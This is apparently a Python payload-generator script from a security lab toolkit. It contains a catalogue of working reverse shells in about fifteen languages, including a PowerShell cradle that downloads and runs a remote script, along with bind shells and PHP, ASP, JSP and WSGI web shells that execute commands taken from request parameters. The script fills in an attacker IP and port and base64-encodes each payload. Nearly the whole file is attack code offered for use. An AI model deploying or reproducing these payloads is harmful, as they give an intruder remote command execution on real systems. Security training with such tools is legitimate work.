#!/usr/bin/env python3
"""Payload generator — reverse shells, bind shells, web shells, stagers.

L4 Cyber Security Lab — Python Assisted Tools
"""
import json, sys, base64
from datetime import datetime, timezone

def now_iso():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")

REVERSE_SHELLS = {
    "bash": "bash -i >& /dev/tcp/{ip}/{port} 0>&1",
    "bash_udp": "bash -i >& /dev/udp/{ip}/{port} 0>&1",
    "python": 'python3 -c \'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{ip}",{port}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);\'',
    "python_compact": 'python -c "import os,socket,pty;s=socket.socket();s.connect((\\"{ip}\\",{port}));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn(\\"/bin/sh\\")"',
    "php": 'php -r \'$s=fsockopen("{ip}",{port});exec("/bin/sh -i <&3 >&3 2>&3");\'',
    "perl": 'perl -e \'use Socket;$i="{ip}";$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");}}\'',
    "nc": "nc -e /bin/sh {ip} {port}",
    "nc_alt": "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {ip} {port} >/tmp/f",
    "powershell": 'powershell -NoP -NonI -W Hidden -Exec Bypass -Command "\\$client = New-Object System.Net.Sockets.TCPClient(\'{ip}\',{port});\\$stream = \\$client.GetStream();[byte[]]\\$bytes = 0..65535|%{{0}};while((\\$i = \\$stream.Read(\\$bytes, 0, \\$bytes.Length)) -ne 0){{;\\$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString(\\$bytes,0, \\$i);\\$sendback = (iex \\$data 2>&1 | Out-String );\\$sendback2 = \\$sendback + \\"PS \\" + (pwd).Path + \\"> \\";\\$sendbyte = ([text.encoding]::ASCII).GetBytes(\\$sendback2);\\$stream.Write(\\$sendbyte,0,\\$sendbyte.Length);\\$stream.Flush()}};\\$client.Close()"',
    "nishang": 'powershell -NoP -NonI -W Hidden -Exec Bypass "IEX(New-Object Net.WebClient).downloadString(\'http://{ip}/payload.ps1\')"',
    "nodejs": '(function(){{var net=require("net"),cp=require("child_process"),sh=cp.spawn("/bin/sh",[]);var client=new net.Socket();client.connect({port},"{ip}",function(){{client.pipe(sh.stdin);sh.stdout.pipe(client);sh.stderr.pipe(client);}});return /a/;}})();',
    "ruby": 'ruby -rsocket -e\'f=TCPSocket.open("{ip}",{port});exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f.fileno,f.fileno,f.fileno)\'',
    "lua": 'lua5.3 -e \'local s=require"socket";local t=s.tcp();t:connect("{ip}",{port});os.execute("/bin/sh -i <&"..t:getfd().." >&"..t:getfd().." 2>&"..t:getfd());\'',
    "awk": 'awk \'BEGIN{{s="/inet/tcp/0/{ip}/{port}";for(;s|&getline c;close(c))while(c|getline)print $0|&s;close(s)}}\'',
    "java": 'Runtime r = Runtime.getRuntime();Process p = r.exec(new String[]{{"/bin/bash","-c","exec 5<>/dev/tcp/{ip}/{port};cat <&5 | while read line; do \\$line 2>&5 >&5; done"}});p.waitFor();',
}

BIND_SHELLS = {
    "bash": "rm -f /tmp/f; mknod /tmp/f p; cat /tmp/f | /bin/sh -i 2>&1 | nc -l -p {port} > /tmp/f",
    "nc": "nc -lvnp {port} -e /bin/sh",
    "python": 'python3 -c \'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.bind(("0.0.0.0",{port}));s.listen(1);conn,addr=s.accept();[os.dup2(conn.fileno(),f)for f in(0,1,2)];subprocess.call(["/bin/sh","-i"])\'',
    "perl": 'perl -e \'use Socket;$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));setsockopt(S,SOL_SOCKET,SO_REUSEADDR,1);bind(S,sockaddr_in($p,INADDR_ANY));listen(S,SOMAXCONN);for(;$p=accept(C,S)){{open(STDIN,">&C");open(STDOUT,">&C");open(STDERR,">&C");exec("/bin/sh -i");}}C->close()\'',
    "php": 'php -r \'set_time_limit(0);$s=socket_create(AF_INET,SOCK_STREAM,SOL_TCP);socket_bind($s,"0.0.0.0",{port});socket_listen($s,1);$c=socket_accept($s);while(trim(socket_read($c,2044))!=="exit"){{socket_write($c,shell_exec(socket_read($c,2044)." 2>&1"));}}socket_close($c);socket_close($s);\'',
    "ruby": 'ruby -rsocket -e\'s=TCPServer.new({port});loop{{c=s.accept;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",c.fileno,c.fileno,c.fileno)}}\'',
}

WEB_SHELLS = {
    "php_simple": '<?php system($_GET["cmd"]); ?>',
    "php_full": '<?php\n// PHP Web Shell - LightCode4\nif(isset($_GET[\"cmd\"])){\n    echo "<pre>" . shell_exec($_GET["cmd"]) . "</pre>";\n}\nif(isset($_FILES[\"file\"])){\n    move_uploaded_file($_FILES[\"file\"][\"tmp_name\"], $_FILES[\"file\"][\"name\"]);\n    echo "Uploaded: " . $_FILES[\"file\"][\"name\"];\n}\n?>',
    "php_b64": '<?php echo shell_exec(base64_decode($_GET["c"])); ?>',
    "asp": '<%\nDim oS\nSet oS = Server.CreateObject("WSCRIPT.SHELL")\nOn Error Resume Next\nIf Request.QueryString("cmd") <> "" Then\n    Dim oR, oU\n    Set oR = oS.Exec("cmd.exe /c " & Request.QueryString("cmd"))\n    Set oU = oR.StdOut\n    Response.Write(oU.ReadAll)\nEnd If\n%>',
    "jsp": '<%@page import="java.io.*"%><%\nString cmd = request.getParameter("cmd");\nif (cmd != null) {\n    Process p = Runtime.getRuntime().exec(cmd);\n    BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));\n    String line;\n    while ((line = br.readLine()) != null) {\n        out.println(line + "\\n");\n    }\n}\n%>',
    "python_wsgi": 'import subprocess, sys\ndef application(environ, start_response):\n    qs = environ.get(\'QUERY_STRING\', \'\')\n    import urllib.parse as up\n    params = up.parse_qs(qs)\n    cmd = params.get(\'cmd\', [\'id\'])[0]\n    try:\n        output = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT)\n    except Exception as e:\n        output = str(e).encode()\n    start_response(\'200 OK\', [(\'Content-Type\', \'text/plain\')])\n    return [output]',
}

def gen_reverse_shell(shell_type: str, ip: str, port: int) -> dict:
    """Generate a reverse shell payload."""
    if shell_type not in REVERSE_SHELLS:
        return {"ok": False, "error": f"Unknown shell: {shell_type}. Options: {list(REVERSE_SHELLS.keys())}"}
    payload = REVERSE_SHELLS[shell_type].format(ip=ip, port=port)
    b64 = base64.b64encode(payload.encode()).decode()
    return {"shell_type": shell_type, "ip": ip, "port": port, "payload": payload, "b64": b64}

def gen_bind_shell(shell_type: str, port: int) -> dict:
    """Generate a bind shell payload."""
    if shell_type not in BIND_SHELLS:
        return {"ok": False, "error": f"Unknown bind shell: {shell_type}. Options: {list(BIND_SHELLS.keys())}"}
    payload = BIND_SHELLS[shell_type].format(port=port)
    b64 = base64.b64encode(payload.encode()).decode()
    return {"shell_type": shell_type, "port": port, "payload": payload, "b64": b64}

def gen_web_shell(shell_type: str) -> dict:
    """Generate a web shell payload."""
    if shell_type not in WEB_SHELLS:
        return {"ok": False, "error": f"Unknown web shell: {shell_type}. Options: {list(WEB_SHELLS.keys())}"}
    payload = WEB_SHELLS[shell_type]
    b64 = base64.b64encode(payload.encode()).decode()
    return {"shell_type": shell_type, "payload": payload, "b64": b64}

def list_shells() -> dict:
    """List all available shell types."""
    return {
        "reverse": list(REVERSE_SHELLS.keys()),
        "bind": list(BIND_SHELLS.keys()),
        "webshell": list(WEB_SHELLS.keys()),
    }

def main():
    if len(sys.argv) < 2:
        print(json.dumps({"ok": False, "error": "Usage: payload_gen_assist.py <action> [args]"}, indent=2)); sys.exit(1)
    action = sys.argv[1]
    try: extra = json.loads(sys.argv[2]) if len(sys.argv) > 2 else {}
    except: extra = {}
    if action == "revshell":
        st = extra.get("type", "bash")
        ip = extra.get("ip", "127.0.0.1")
        port = extra.get("port", 4444)
        print(json.dumps({"ok": True, "action": "revshell", **gen_reverse_shell(st, ip, port), "ts": now_iso()}, indent=2))
    elif action == "bindshell":
        st = extra.get("type", "nc")
        port = extra.get("port", 4444)
        print(json.dumps({"ok": True, "action": "bindshell", **gen_bind_shell(st, port), "ts": now_iso()}, indent=2))
    elif action == "webshell":
        st = extra.get("type", "php_simple")
        print(json.dumps({"ok": True, "action": "webshell", **gen_web_shell(st), "ts": now_iso()}, indent=2))
    elif action == "list":
        print(json.dumps({"ok": True, "action": "list", **list_shells(), "ts": now_iso()}, indent=2))
    else:
        print(json.dumps({"ok": False, "error": f"Unknown action: {action}"}, indent=2))

if __name__ == "__main__":
    main()